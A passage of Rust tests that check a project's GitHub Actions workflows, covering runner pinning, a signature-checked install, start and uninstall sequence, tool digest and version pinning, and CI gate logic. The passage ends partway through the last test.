/// Each job of every workflow runs on a GitHub-hosted runner named by its version, Ubuntu 24.04,
/// on amd64 or on arm64, or macOS 26 for the two jobs of the macOS archive: never on a runner of the repository, and never on `ubuntu-latest`, whose
/// coreutils are not GNU since Ubuntu 26.04. A job leaves nothing for the next one, so no workflow
/// recovers, guards or labels what an earlier job left, and the script of those guards is gone.
#[test]
fn every_job_runs_on_a_hosted_runner_by_version() {
    let allowed = ["runs-on: ubuntu-24.04", BY_ARCH, BY_PLAN];
    let mut names = Vec::new();
    for name in [
        "ci.yml",
        "release.yml",
        "scheduled.yml",
        "codeql.yml",
        "coverage.yml",
    ] {
        let text = workflow(name);
        for (job, body) in jobs(&text) {
            let runs: Vec<&str> = body
                .lines()
                .map(str::trim)
                .filter(|line| line.starts_with("runs-on:"))
                .collect();
            assert_eq!(
                runs.len(),
                1,
                "{name}: {job} names its runner {} times",
                runs.len()
            );
            assert!(
                allowed.contains(&runs[0]),
                "{name}: {job} runs on `{}`",
                runs[0]
            );
            assert_eq!(
                runs[0] == BY_PLAN,
                name == "release.yml" && ["build-macos", "macos"].contains(&job.as_str()),
                "{name}: {job} runs on `{}`",
                runs[0]
            );
            if runs[0] == BY_ARCH {
                assert!(
                    body.lines()
                        .any(|line| line.trim() == "arch: [amd64, arm64]"),
                    "{name}: {job} picks its runner by a matrix it lacks"
                );
            }
            names.push(format!("{name}: {job}"));
        }
        // The comments may name the old runner and the image to avoid, to say why.
        let code: String = text
            .lines()
            .filter(|line| !line.trim_start().starts_with('#'))
            .collect::<Vec<_>>()
            .join("\n");
        for word in [
            "self-hosted",
            "ubuntu-latest",
            "runner.environment",
            "runner.sh",
            "TEST_LABEL",
            "org.tadoru.test",
            "cache-bin",
        ] {
            assert!(!code.contains(word), "{name} names {word}");
        }
    }
    assert!(names.len() > 20, "found only {names:?}");
    assert!(
        !root().join("packaging/runner.sh").exists(),
        "packaging/runner.sh is back"
    );
    let script = std::fs::read_to_string(root().join("tools/differential/run.sh"))
        .expect("tools/differential/run.sh");
    assert!(
        !script.contains("TEST_LABEL"),
        "tools/differential/run.sh labels for a recovery"
    );
}

/// `unit` installs and starts through the signed copy of the install script, with the signed copy
/// of the payload as its release, and removes through the script of the payload itself. The step
/// that checks and unpacks the payload holds the script to the file of the checkout with `cmp`,
/// before `signed-copy.sh` copies it and before any run of it. The script of the payload first
/// refuses the signature of the copy. The install must say that it checked the signature. The
/// install and the start name the copy with `--from` and the version of the plan, the start adds
/// `--start` and checks the line of the served binary, and `--uninstall` runs last, before the
/// journal. The removal step asserts that the binary and the unit are gone, and that the roots,
/// what the server wrote in them, and the account stay. It removes nothing itself: the hosted
/// runner is gone after the job. Break: start the service with `systemctl start` again, drop the
/// check of the account after the removal, run the script of the checkout, or drop the `cmp`.
#[test]
fn unit_installs_starts_and_removes_through_the_install_script() {
    let (_, unit) = test_jobs()
        .into_iter()
        .find(|(name, _)| name == "unit")
        .expect("release.yml has a job unit");
    let steps = steps(&unit);
    let named = |name: &str| {
        steps
            .iter()
            .position(|step| step.starts_with(&format!("name: {name}\n")))
            .unwrap_or_else(|| panic!("unit has no step {name}"))
    };
    let lines_of = |at: usize| -> Vec<&str> { steps[at].lines().map(str::trim).collect() };
    let script = "TMPDIR=\"$RUNNER_TEMP\" sh \"$RUNNER_TEMP/release-payload/tadoru-install.sh\"";
    let signed = "TMPDIR=\"$RUNNER_TEMP\" sh \"$RUNNER_TEMP/release-signed/tadoru-install.sh\"";
    let from = "--from \"$RUNNER_TEMP/release-signed/release\" --version \"$VERSION\"";
    let copy = named("Sign a copy of the payload");
    let refuses = named("The published script refuses the key of this job");
    let install = named("Install it");
    let start = named("Start the service");
    let remove = named("The script removes the service and keeps the roots");
    let journal = named("Show the journal");
    assert!(
        install < start && start < remove,
        "unit installs, starts and removes in this order"
    );
    assert_eq!(
        (remove + 1, journal),
        (journal, steps.len() - 1),
        "the removal is the last step before the journal"
    );
    assert_eq!(
        (copy + 1, refuses + 1),
        (refuses, install),
        "the copy, the refusal and the install come in this order"
    );
    // The first line of any step after the refusal that runs an installer is the install of
    // "Install it", and it is the signed copy with `--from`. A comparison with `cmp` runs nothing.
    // "Running it twice is safe" comes after, so no `install.sh` runs before the script.
    let first = steps
        .iter()
        .enumerate()
        .flat_map(|(at, step)| step.lines().map(str::trim).map(move |line| (at, line)))
        .find(|(at, line)| {
            *at != refuses && line.contains("install.sh") && !line.starts_with("cmp ")
        })
        .expect("unit runs an installer");
    assert_eq!(
        first.0, install,
        "an installer runs before the install step: {first:?}"
    );
    assert!(
        first.1.starts_with(&format!("{signed} {from}")),
        "the first installer is not the script with --from: {}",
        first.1
    );
    assert!(
        install < named("Running it twice is safe"),
        "the second run of install.sh comes before the install step"
    );
    assert!(
        lines_of(install).contains(&format!("{signed} {from} \\").as_str())
            && lines_of(install).contains(&"| tee \"$RUNNER_TEMP/install.out\"")
            && lines_of(install).contains(&"grep -qx 'tadoru-install: signature: the release key signed SHA256SUMS' \"$RUNNER_TEMP/install.out\" || {"),
        "the install step: {:?}",
        lines_of(install)
    );
    let refusal = lines_of(refuses);
    for line in [
        format!("{script} {from} \\").as_str(),
        "> \"$RUNNER_TEMP/refused.out\" 2>&1 || code=$?",
        "[ \"$code\" = 4 ] || {",
        "grep -qE '^tadoru-install: SHA256SUMS\\.sig of .* is not a signature of SHA256SUMS by a release key of this script\\.$' \"$RUNNER_TEMP/refused.out\" || {",
    ] {
        assert!(refusal.contains(&line), "the refusal lacks `{line}`");
    }
    let start_lines = lines_of(start);
    assert!(
        start_lines.contains(&format!("{signed} {from} --start \\").as_str())
            && start_lines.contains(&"| tee \"$RUNNER_TEMP/start.out\""),
        "the start step: {start_lines:?}"
    );
    assert!(
        start_lines.contains(
            &"served=\"tadoru-install: served: the process [0-9]* runs /usr/bin/tadoru, tadoru $VERSION\""
        ) && start_lines.contains(&"grep -qx \"$served\" \"$RUNNER_TEMP/start.out\" || {"),
        "the start step does not read the line of the served binary: {start_lines:?}"
    );
    assert!(
        !steps[start].contains("systemctl start") && !steps[start].contains("tadoru health"),
        "the start step starts or waits without the script"
    );
    let remove_lines = lines_of(remove);
    assert!(
        remove_lines.contains(
            &format!("{script} --uninstall | tee \"$RUNNER_TEMP/uninstall.out\"").as_str()
        ),
        "the removal step: {remove_lines:?}"
    );
    for line in [
        "for line in '  sudo rm -rf /etc/tadoru /var/lib/tadoru' '  sudo userdel tadoru'; do",
        "grep -qxF -- \"$line\" \"$RUNNER_TEMP/uninstall.out\" || {",
        "for path in /usr/bin/tadoru /etc/systemd/system/tadoru.service; do",
        "if [ -e \"$path\" ] || [ -L \"$path\" ]; then",
        "[ \"$state\" = \"inactive\" ] || {",
        "for file in /etc/tadoru/node.toml /var/lib/tadoru/state.sqlite; do",
        "sudo test -f \"$file\" || {",
        "getent passwd tadoru >/dev/null || {",
        "getent group tadoru >/dev/null || {",
    ] {
        assert!(
            remove_lines.contains(&line),
            "the removal step lacks `{line}`"
        );
    }
    for word in [
        "rm ",
        "userdel",
        "groupdel",
        "systemctl stop",
        "systemctl disable",
    ] {
        assert!(
            !remove_lines
                .iter()
                .any(|line| line.starts_with(word) || line.starts_with(&format!("sudo {word}"))),
            "the removal step runs {word} itself"
        );
    }
    assert!(
        unit.contains("VERSION: ${{ needs.plan.outputs.version }}"),
        "unit does not take the version of the plan, which the script runs with"
    );
    // The script of the payload is the file of the checkout: one `cmp`, in the step that
    // checks and unpacks the payload, after unpack-payload.sh and before the install.
    let unpack = named("Check and unpack the payload");
    let compare =
        "cmp -- packaging/tadoru-install.sh \"$RUNNER_TEMP/release-payload/tadoru-install.sh\"";
    let unpack_lines = lines_of(unpack);
    let compared = unpack_lines.iter().position(|line| *line == compare);
    let unpacked = unpack_lines
        .iter()
        .position(|line| line.starts_with("packaging/release/unpack-payload.sh "));
    assert!(
        matches!((unpacked, compared), (Some(unpacked), Some(compared)) if unpacked < compared)
            && unpack < copy,
        "unit does not hold the script of the payload to the checkout before it runs it: {unpack_lines:?}"
    );
    // Two runs of the script of the payload, two of the signed copy, and the one comparison. No step
    // runs the script of the checkout.
    let named_lines: Vec<&str> = steps
        .iter()
        .flat_map(|step| step.lines().map(str::trim))
        .filter(|line| line.contains("tadoru-install.sh"))
        .collect();
    let runs: Vec<&str> = named_lines
        .iter()
        .copied()
        .filter(|line| *line != compare)
        .collect();
    assert_eq!(
        named_lines.len(),
        runs.len() + 1,
        "unit compares the script once: {named_lines:?}"
    );
    let kinds: Vec<bool> = runs.iter().map(|line| line.starts_with(signed)).collect();
    assert_eq!(kinds, [false, true, true, false], "the runs: {runs:?}");
    assert!(
        runs.iter()
            .all(|line| line.starts_with(script) || line.starts_with(signed)),
        "a run of another script: {runs:?}"
    );
}

/// `root-tests` of scheduled.yml builds the binary from source, then installs it. Its runner is a
/// machine of this job alone, so the service test makes the marker of a disposable host right
/// before it runs, and runs as root. The two tmpfs tests mount their tmpfs of 96 MB, give it to the
/// user of the job, and run as that user. Each of the three tests counts the tests that it names.
/// No job of a release or of the gate makes the marker.
#[test]
fn the_root_tests_build_install_and_make_their_marker() {
    let text = workflow("scheduled.yml");
    let (_, job) = jobs(&text)
        .into_iter()
        .find(|(name, _)| name == "root-tests")
        .expect("scheduled.yml has a job root-tests");
    let steps = steps(&job);
    let lines: Vec<String> = steps
        .iter()
        .flat_map(|step| {
            step.lines()
                .map(|line| line.trim().to_owned())
                .collect::<Vec<_>>()
        })
        .collect();
    let at = |text: &str| {
        lines
            .iter()
            .position(|line| line == text)
            .unwrap_or_else(|| panic!("root-tests lacks `{text}`"))
    };
    let build = lines
        .iter()
        .position(|line| line.ends_with("cargo build --release --bin tadoru"))
        .expect("root-tests builds the binary");
    let install = at("run: sudo packaging/install.sh --binary target/release/tadoru");
    assert!(
        build < install,
        "root-tests installs a binary that it did not build"
    );
    let marker = "sudo touch /etc/tadoru-disposable-test-host";
    let made: Vec<&String> = lines
        .iter()
        .filter(|line| line.contains("tadoru-disposable-test-host"))
        .collect();
    assert_eq!(
        made,
        [marker],
        "root-tests makes the marker of a disposable host once"
    );
    let service = at(
        "sudo TADORU_TEST_SYSTEMD=127.0.0.1:53 timeout 540 \"$TEST_BIN_service_memory\" --ignored \\",
    );
    assert_eq!(
        at(marker) + 1,
        service,
        "the service test runs without its marker"
    );
    let small = steps
        .iter()
        .find(|step| step.contains("TADORU_TEST_SMALL_TMPFS"))
        .expect("the tmpfs tests");
    let small: Vec<&str> = small.lines().map(str::trim).collect();
    let order = [
        "small=\"$RUNNER_TEMP/small-tmpfs\"",
        "sudo mount -t tmpfs -o size=160m tadoru-test-tmpfs \"$small\"",
        "sudo chown \"$(id -u):$(id -g)\" \"$small\"",
        "TADORU_TEST_SMALL_TMPFS=\"$small\" \\",
        "timeout 420 \"$TEST_BIN_telemetry_memory\" --ignored --test-threads=1 \\",
    ];
    let found: Vec<usize> = order
        .iter()
        .map(|line| {
            small
                .iter()
                .position(|found| found == line)
                .unwrap_or_else(|| panic!("the tmpfs tests lack `{line}`"))
        })
        .collect();
    assert!(
        found.windows(2).all(|pair| pair[0] < pair[1]),
        "the tmpfs tests run out of order: {found:?}"
    );
    for (text, needs) in [
        ("TADORU_TEST_SYSTEMD=127.0.0.1:53", "1 passed"),
        (
            "a_tmpfs_with_too_little_room_turns_telemetry_off_and_dns_answers",
            "2 passed",
        ),
        ("dns_answers_while_the_store_in_memory_is_full", "2 passed"),
    ] {
        let step = steps
            .iter()
            .find(|step| step.contains(text))
            .unwrap_or_else(|| panic!("root-tests does not run {text}"));
        assert!(
            step.contains(&format!("test result: ok\\. {needs}; 0 failed; 0 ignored;")),
            "root-tests does not count {text}"
        );
    }
    for name in ["release.yml", "ci.yml"] {
        assert!(
            !workflow(name).contains("tadoru-disposable-test-host"),
            "a job of {name} makes the marker of a disposable host"
        );
    }
}

/// scheduled.yml runs on a clock or by hand, on hosted runners, with a read of the checkout. Its
/// runs share one group and never cancel a run that runs. Its jobs need no other job, so they run
/// side by side, and a failure of one hides no other. Each job runs only for `main`. The input
/// `suite` keeps each suite of the old extended checks, and each suite selects a job.
#[test]
fn the_scheduled_checks_run_side_by_side() {
    let text = workflow("scheduled.yml");
    let lines: Vec<&str> = text.lines().collect();
    for line in [
        "  schedule:",
        "    - cron: \"0 3 * * 1-6\"",
        "    - cron: \"0 3 * * 0\"",
        "  workflow_dispatch:",
        "permissions:",
        "  contents: read",
        "concurrency:",
        "  group: ${{ github.ref == 'refs/heads/main' && 'scheduled' || format('scheduled-{0}', github.run_id) }}",
        "  cancel-in-progress: false",
    ] {
        assert!(lines.contains(&line), "scheduled.yml lacks `{line}`");
    }
    assert!(
        !text.contains("queue:"),
        "scheduled.yml keeps a queue of runs"
    );
    let options: Vec<&str> = lines
        .iter()
        .skip_while(|line| line.trim() != "suite:")
        .skip_while(|line| line.trim() != "options:")
        .skip(1)
        .take_while(|line| line.trim().starts_with("- "))
        .map(|line| line.trim().trim_start_matches("- "))
        .collect();
    for old in [
        "all",
        "bench",
        "differential",
        "blocklists",
        "forwarders",
        "bounds",
        "lookups",
    ] {
        assert!(options.contains(&old), "the suite {old} is gone");
    }
    let jobs = jobs(&text);
    let mut chosen = Vec::new();
    for (name, job) in &jobs {
        let job = format!("\n{job}");
        assert!(
            job.contains("\n    runs-on: ubuntu-24.04\n"),
            "{name} runs elsewhere"
        );
        assert!(
            !job.contains("\n    needs:"),
            "{name} waits for another job"
        );
        // The rotation reads the day of its run from the API of the runs, and nothing more. No
        // job writes.
        let reads_its_run = "\n    permissions:\n      actions: read\n      contents: read\n";
        let asks = job.matches("permissions:").count();
        if name == "fuzz-rotation" {
            assert!(
                asks == 1 && job.contains(reads_its_run),
                "{name} asks for more than a read of its run"
            );
        } else {
            assert_eq!(asks, 0, "{name} asks for a permission");
        }
        // A sanitizer build of a fuzz workspace takes several gigabytes of the 14 that a hosted
        // runner has free.
        if name.contains("fuzz") {
            assert!(
                steps(&job)
                    .iter()
                    .any(|step| step.starts_with("name: Free disk space")),
                "{name} builds the fuzz targets without freeing disk"
            );
        }
        let condition = job
            .lines()
            .find_map(|line| line.strip_prefix("    if: "))
            .unwrap_or_else(|| panic!("{name} has no condition"));
        // Each job runs only for `main`, whatever the event: the copy of this file on `main` runs
        // nothing for a run by hand of another branch. The rest of the condition is one group in
        // parentheses, so no `||` can bypass the branch.
        let group = condition
            .strip_prefix("${{ github.ref == 'refs/heads/main' && (")
            .and_then(|rest| rest.strip_suffix(") }}"))
            .unwrap_or_else(|| panic!("{name} runs for a branch other than main: {condition}"));
        let mut depth = 0_i32;
        for byte in group.bytes() {
            match byte {
                b'(' => depth += 1,
                b')' => depth -= 1,
                _ => {}
            }
            assert!(depth >= 0, "{name} closes its group early: {condition}");
        }
        assert_eq!(depth, 0, "{name} leaves a group open: {condition}");
        assert!(
            condition.contains("inputs.suite == 'all'"),
            "{name} is not in the suite all"
        );
        chosen.extend(
            options
                .iter()
                .filter(|suite| condition.contains(&format!("inputs.suite == '{suite}'")))
                .copied(),
        );
    }
    let mut chosen: Vec<&str> = chosen.into_iter().filter(|suite| *suite != "all").collect();
    chosen.sort_unstable();
    let mut wanted: Vec<&str> = options
        .into_iter()
        .filter(|suite| *suite != "all")
        .collect();
    wanted.sort_unstable();
    assert_eq!(chosen, wanted, "each suite selects one job");
}

/// `.github/workflows/README.md` is the map: it has a row for each workflow file, and names no file
/// that is gone. The two scheduled files that `scheduled.yml` replaced stay gone.
#[test]
fn the_map_of_the_workflows_names_each_file() {
    let dir = root().join(".github/workflows");
    let map = std::fs::read_to_string(dir.join("README.md")).expect("the map of the workflows");
    let mut files: Vec<String> = std::fs::read_dir(&dir)
        .expect("the workflows")
        .map(|entry| {
            entry
                .expect("an entry")
                .file_name()
                .to_string_lossy()
                .into_owned()
        })
        .filter(|name| name.ends_with(".yml") || name.ends_with(".yaml"))
        .collect();
    files.sort_unstable();
    let rows: Vec<String> = map
        .lines()
        .filter_map(|line| line.strip_prefix("| `"))
        .filter_map(|rest| rest.split_once('`'))
        .map(|(name, _)| name.to_owned())
        .collect();
    let mut sorted = rows.clone();
    sorted.sort_unstable();
    assert_eq!(
        sorted, files,
        "the map has a row for each workflow and for no other file"
    );
    for gone in ["extended-checks.yml", "nightly-fuzz.yml", "packaging.yml"] {
        assert!(!files.contains(&gone.to_owned()), "{gone} is back");
        assert!(!map.contains(gone), "the map names {gone}");
    }
}

/// Each path that a workflow, the CodeQL config or an ignore file gives under `tools/` is there, and none gives the
/// old places `bench/` and `differential/` at the root. A script that a job runs from a path that
/// moved fails at night, on the one run that nothing else exercises.
#[test]
fn each_tool_path_of_a_workflow_is_there() {
    let mut files = vec![
        root().join(".github/codeql/codeql-config.yml"),
        root().join(".dockerignore"),
        root().join(".gitignore"),
    ];
    for entry in std::fs::read_dir(root().join(".github/workflows")).expect("the workflows") {
        let path = entry.expect("an entry").path();
        if path.extension().is_some_and(|ext| ext == "yml") {
            files.push(path);
        }
    }
    let mut seen = 0;
    for file in files {
        let text = std::fs::read_to_string(&file).expect("a workflow");
        for word in text.split(|c: char| c.is_whitespace() || "\"'`(),".contains(c)) {
            let word = word.strip_prefix("./").unwrap_or(word);
            if !["tools/", "bench/", "differential/"]
                .iter()
                .any(|start| word.starts_with(start))
                || word.contains(['$', '{'])
            {
                continue;
            }
            let path = word
                .trim_end_matches(['.', ':', ';'])
                .trim_end_matches("**");
            seen += 1;
            assert!(
                root().join(path).exists(),
                "{} names {path}, and it is not there",
                file.display()
            );
        }
    }
    assert!(seen > 10, "found only {seen} paths under tools/");
}

/// The workflow lint holds both installers to POSIX sh, after the lint of the workflows. A shell
/// that is not bash runs them, so a bashism must fail here.
#[test]
fn the_workflow_lint_holds_both_installers_to_posix_sh() {
    let ci = workflow("ci.yml");
    let lines: Vec<&str> = ci.lines().map(str::trim).collect();
    let at = |line: &str| {
        lines
            .iter()
            .position(|found| *found == line)
            .unwrap_or_else(|| panic!("the workflow lint lacks `{line}`"))
    };
    let lint = at("run: '\"$RUNNER_TEMP/jactionlint\" -color .github/workflows/*.yml'");
    let installers =
        at("run: shellcheck --shell=sh packaging/install.sh packaging/tadoru-install.sh");
    assert!(
        lint < installers,
        "the installers are checked before the lint of the workflows"
    );
}

/// The workflow lint runs a pinned shellcheck, checked by its digest and first on the path, so
/// jactionlint uses it too, whatever the runner carries. It runs on every script of
/// `packaging/release/`, which jactionlint does not read.
#[test]
fn the_workflow_lint_checks_each_script_of_the_release() {
    let ci = workflow("ci.yml");
    let lines: Vec<&str> = ci.lines().map(str::trim).collect();
    let at = |line: &str| {
        lines
            .iter()
            .position(|found| *found == line)
            .unwrap_or_else(|| panic!("the workflow lint lacks `{line}`"))
    };
    at("SHELLCHECK_VERSION: 0.10.0");
    at("SHELLCHECK_SHA256: 6c881ab0698e4e6ea235245f22832860544f17ba386442fe7e9d629f8cbedf87");
    let checked = at("echo \"$SHELLCHECK_SHA256  $RUNNER_TEMP/$archive\" | sha256sum --check");
    let unpacked = at("tar -xJf \"$RUNNER_TEMP/$archive\" -C \"$RUNNER_TEMP\"");
    let first = at("echo \"$RUNNER_TEMP/shellcheck-v${SHELLCHECK_VERSION}\" >> \"$GITHUB_PATH\"");
    let lint = at("run: '\"$RUNNER_TEMP/jactionlint\" -color .github/workflows/*.yml'");
    let scripts = at("run: shellcheck packaging/release/*.sh");
    assert!(
        checked < unpacked && unpacked < first && first < lint && lint < scripts,
        "shellcheck is not checked, unpacked and first on the path before jactionlint runs"
    );
    let any_script = std::fs::read_dir(root().join("packaging/release"))
        .expect("packaging/release")
        .any(|entry| {
            entry
                .expect("an entry")
                .file_name()
                .to_string_lossy()
                .ends_with(".sh")
        });
    assert!(any_script, "packaging/release holds no script to check");
}

/// `image-source` of `ci.yml` builds `packaging/Dockerfile` with the commit time and the short
/// hash, and checks that the version names that hash. `ci passed` needs every other job, this one
/// included, and fails where this one failed, but where a push to `main` skipped it.
#[test]
fn image_source_builds_the_dockerfile_and_is_inside_the_gate() {
    let ci = workflow("ci.yml");
    let jobs = jobs(&ci);
    let (_, job) = jobs
        .iter()
        .find(|(name, _)| name == "image-source")
        .expect("ci.yml has a job image-source");
    let lines: Vec<&str> = job.lines().map(str::trim).collect();
    for line in [
        "name: the image builds from source and answers",
        "docker build -f packaging/Dockerfile -t tadoru-test:source \\",
        "--build-arg SOURCE_DATE_EPOCH=\"$(git log -1 --format=%ct)\" \\",
        "--build-arg TADORU_COMMIT=\"$(git rev-parse --short HEAD)\" .",
        "printf '%s\\n' \"$said\" | grep -qF \"($(git rev-parse --short HEAD))\" || {",
    ] {
        assert!(lines.contains(&line), "image-source lacks `{line}`");
    }
    gate_holds_every_job(&ci);
}

/// `ci passed` needs every other job of ci.yml, in the order of the file, names each once in
/// RESULTS or LATE, and runs whatever they ended with. Only the benches and the image have a
/// condition, which skips them on a push to `main`: LATE names those two. Its script passes only
/// where every job succeeded, but for those two skipped on a push: a skipped job is not a passed one.
fn gate_holds_every_job(ci: &str) {
    let jobs = jobs(ci);
    let others: Vec<&str> = jobs
        .iter()
        .map(|(name, _)| name.as_str())
        .filter(|name| *name != "ci-passed")
        .collect();
    let gate = format!(
        "  ci-passed:\n{}",
        jobs.iter()
            .find(|(name, _)| name == "ci-passed")
            .expect("ci passed")
            .1
    );
    let needs = gate
        .lines()
        .find_map(|line| line.trim().strip_prefix("needs: ["))
        .and_then(|rest| rest.strip_suffix(']'))
        .expect("ci passed needs a list");
    assert_eq!(needs.split(", ").collect::<Vec<_>>(), others);
    let named = |key: &str| -> Vec<String> {
        gate.lines()
            .find_map(|line| line.trim().strip_prefix(key))
            .unwrap_or_else(|| panic!("ci passed has {key}"))
            .split_whitespace()
            .filter(|word| !matches!(*word, "${{" | "}}"))
            .map(|word| {
                word.strip_prefix("needs.")
                    .and_then(|rest| rest.strip_suffix(".result"))
                    .unwrap_or_else(|| panic!("{key} holds `{word}`"))
                    .to_owned()
            })
            .collect()
    };
    let late = named("LATE: ");
    assert_eq!(late, ["benches", "image-source"]);
    let mut results = named("RESULTS: ");
    results.extend(late.iter().cloned());
    results.sort();
    let mut sorted = others.clone();
    sorted.sort_unstable();
    assert_eq!(results, sorted, "ci passed names each job it needs once");
    for (name, job) in &jobs {
        if late.contains(name) {
            assert!(
                job.contains("\n    if: ${{ github.event_name != 'push' }}\n"),
                "{name} runs on a push"
            );
        } else if name != "ci-passed" {
            assert!(!job.contains("\n    if:"), "{name} can skip");
        }
    }
    assert!(
        gate.contains("\n    if: always()\n"),
        "ci passed runs after a failed job"
    );
    let check = gate
        .split("\n      - ")
        .nth(1)
        .expect("ci passed has a step")
        .to_owned();
    let script = publish_job::script(&check);
    let all = "success success success";
    for (results, late, event, passes) in [
        (all, "success success", "pull_request", true),
        (all, "skipped skipped", "push", true),
        (all, "skipped skipped", "pull_request", false),
        (all, "failure skipped", "push", false),
        ("success skipped success", "success success", "push", false),
        (
            "success failure success",
            "success success",
            "pull_request",
            false,
        ),
        (
            "success cancelled success",
            "success success",
            "push",
            false,
        ),
    ] {
        let ran = std::process::Command::new("bash")
            .args(["--noprofile", "--norc", "-eo", "pipefail", "-c", &script])
            .env("RESULTS", results)
            .env("LATE", late)
            .env("EVENT", event)
            .output()
            .expect("bash starts");
        assert_eq!(
            ran.status.success(),
            passes,
            "{results} / {late} on {event}"
        );
    }
}

/// The console job runs the five checks of docs/console/building.md, with a mise that its digest
/// checks before it runs, and `ci passed` needs it.
#[test]
fn the_console_checks_run_with_a_checked_mise() {
    let ci = workflow("ci.yml");
    let jobs = jobs(&ci);
    let (_, console) = jobs
        .iter()
        .find(|(name, _)| name == "console")
        .expect("ci.yml has a job console");
    let lines: Vec<&str> = console.lines().map(str::trim).collect();
    let at = |line: &str| {
        lines
            .iter()
            .position(|found| *found == line)
            .unwrap_or_else(|| panic!("the console job lacks `{line}`"))
    };
    let checked = at("echo \"$MISE_SHA256  $home/bin/mise\" | sha256sum --check --strict");
    let first = at("\"$home/bin/mise\" --version");
    assert!(checked < first, "mise runs before its check");
    // As in the build of a release: no file of mise above the checkout counts.
    assert!(
        at("echo \"MISE_CEILING_PATHS=$(dirname \"$GITHUB_WORKSPACE\")\"") < first,
        "mise reads the files above the checkout"
    );
    let install = at("run: mise exec -- pnpm install --frozen-lockfile");
    for script in ["lint", "type-check", "format:check", "test:run", "build"] {
        assert!(
            install < at(&format!("run: mise exec -- pnpm {script}")),
            "the console job runs {script} before its packages"
        );
    }
}

/// Each install of cargo-fuzz names an exact version, so a push or a night builds no newer release
/// of crates.io.
#[test]
fn each_install_of_cargo_fuzz_names_its_version() {
    for name in ["ci.yml", "scheduled.yml"] {
        let text = workflow(name);
        let installs: Vec<&str> = text
            .lines()
            .map(str::trim)
            .filter(|line| line.contains("cargo install cargo-fuzz"))
            .collect();
        assert!(!installs.is_empty(), "{name} installs no cargo-fuzz");
        for line in installs {
            assert_eq!(
                line, "run: cargo install cargo-fuzz --version 0.13.2 --locked",
                "{name}"
            );
        }
    }
}

/// Each install of cargo-deny names an exact version, the same in each file, so the
/// check of the advisories runs the same tool on a push and at night.
#[test]
fn each_install_of_cargo_deny_names_its_version() {
    let mut seen = Vec::new();
    for name in ["ci.yml", "scheduled.yml"] {
        let text = workflow(name);
        let installs: Vec<&str> = text
            .lines()
            .map(str::trim)
            .filter(|line| line.contains("cargo install cargo-deny"))
            .collect();
        assert!(!installs.is_empty(), "{name} installs no cargo-deny");
        for line in installs {
            let version = line
                .strip_prefix("run: cargo install cargo-deny --version ")
                .and_then(|rest| rest.strip_suffix(" --locked"))
                .unwrap_or_else(|| panic!("{name} installs cargo-deny as `{line}`"));
            assert!(
                version.split('.').count() == 3
                    && version.split('.').all(|part| part.parse::<u32>().is_ok()),
                "{name} names the version {version}"
            );
            seen.push(version.to_string());
        }
    }
    seen.dedup();
    assert_eq!(seen.len(), 1, "the files name different versions: {seen:?}");
}

/// The manifests of the workspaces that have a Cargo.lock of their own: the root and each `fuzz`
/// directory, one level or two levels below the root, as a path with `/` and no leading `./`.
fn lock_manifests() -> Vec<String> {
    let skipped = |name: &str| name.starts_with('.') || name == "target" || name == "node_modules";
    let dirs = |dir: &std::path::Path| -> Vec<PathBuf> {
        let mut found: Vec<PathBuf> = std::fs::read_dir(dir)
            .unwrap_or_else(|error| panic!("{}: {error}", dir.display()))
            .map(|entry| entry.expect("a directory entry").path())
            .filter(|path| {
                path.is_dir()
                    && !skipped(
                        &path
                            .file_name()
                            .expect("a directory has a name")
                            .to_string_lossy(),
                    )
            })
            .collect();
        found.sort();
        found
    };
    let root = root();
    let mut out = vec!["Cargo.toml".to_string()];
    for first in dirs(&root) {
        let mut candidates = vec![first.clone()];
        candidates.extend(dirs(&first));
        for dir in candidates {
            if dir.join("fuzz/Cargo.toml").is_file() {
                let relative = dir.strip_prefix(&root).expect("under the root");
                out.push(format!("{}/fuzz/Cargo.toml", relative.display()));
            }
        }
    }
    out
}

/// Whether `word`, a path of the loop of a job, names `path`. A `*` stands for one whole segment.
fn word_names(word: &str, path: &str) -> bool {
    let (word, path): (Vec<&str>, Vec<&str>) =
        (word.split('/').collect(), path.split('/').collect());
    word.len() == path.len() && word.iter().zip(&path).all(|(w, p)| *w == "*" || w == p)
}

/// The job that reads the advisories reads the Cargo.lock of the root and of each fuzz workspace
/// (each has its own), with `--locked`, so a lock that has drifted from its manifest fails. A fuzz
/// workspace added later is read with no edit of the job, and the test fails where a word of the
/// loop no longer names one.
#[test]
fn the_advisories_job_reads_each_fuzz_lock() {
    let manifests = lock_manifests();
    assert!(
        manifests.len() > 2 && manifests.iter().any(|m| m == "crates/acme/fuzz/Cargo.toml"),
        "found only {manifests:?}"
    );
    for name in ["ci.yml", "scheduled.yml"] {
        let text = workflow(name);
        let (_, job) = jobs(&text)
            .into_iter()
            .find(|(job, _)| job == "advisories")
            .unwrap_or_else(|| panic!("{name} has no job `advisories`"));
        let step = steps(&job)
            .into_iter()
            .find(|step| step.contains("cargo deny"))
            .unwrap_or_else(|| panic!("{name}: no step runs cargo deny"));
        let words: Vec<&str> = step
            .lines()
            .map(str::trim)
            .find_map(|line| {
                line.strip_prefix("for manifest in ")
                    .and_then(|rest| rest.strip_suffix("; do"))
            })
            .unwrap_or_else(|| panic!("{name}: the step has no `for manifest in ...; do`"))
            .split(' ')
            .collect();
        for manifest in &manifests {
            assert!(
                words.iter().any(|word| word_names(word, manifest)),
                "{name}: the advisories job does not read {manifest}; its loop has {words:?}"
            );
        }
        let deny = step
            .lines()
            .map(str::trim)
            .find(|line| line.starts_with("cargo deny"))
            .unwrap_or_else(|| panic!("{name}: no line runs cargo deny"));
        assert!(
            deny.starts_with(
                r#"cargo deny --locked $offline --manifest-path "$manifest" check advisories"#
            ),
            "{name}: cargo deny must read each lock with --locked and --manifest-path, not `{deny}`"
        );
        // A failed read fails the job: the failure sets `status`, and the step ends on it.
        assert!(
            deny.ends_with("|| {") && step.contains("status=1"),
            "{name}: a failed `cargo deny` must set status=1"
        );
        assert_eq!(
            step.lines().map(str::trim).rfind(|line| !line.is_empty()),
            Some(r#"exit "$status""#),
            "{name}: the step must end with exit \"$status\""
        );
        assert!(
            !step.contains("|| true"),
            "{name}: the step hides a failure with `|| true`"
        );
        assert!(
            !job.contains("continue-on-error"),
            "{name}: the job `advisories` has continue-on-error"
        );
    }
}

/// Each job of ci.yml runs on a hosted runner, Ubuntu 24.04 by name, on every event. ci.yml starts
/// on no event that runs with the secrets of the repository for the code of a pull request, and no
/// job asks to write.
#[test]
fn a_pull_request_runs_each_job_of_ci_on_a_hosted_runner() {
    let ci = workflow("ci.yml");
    let routing = "    runs-on: ubuntu-24.04";
    let jobs = jobs(&ci);
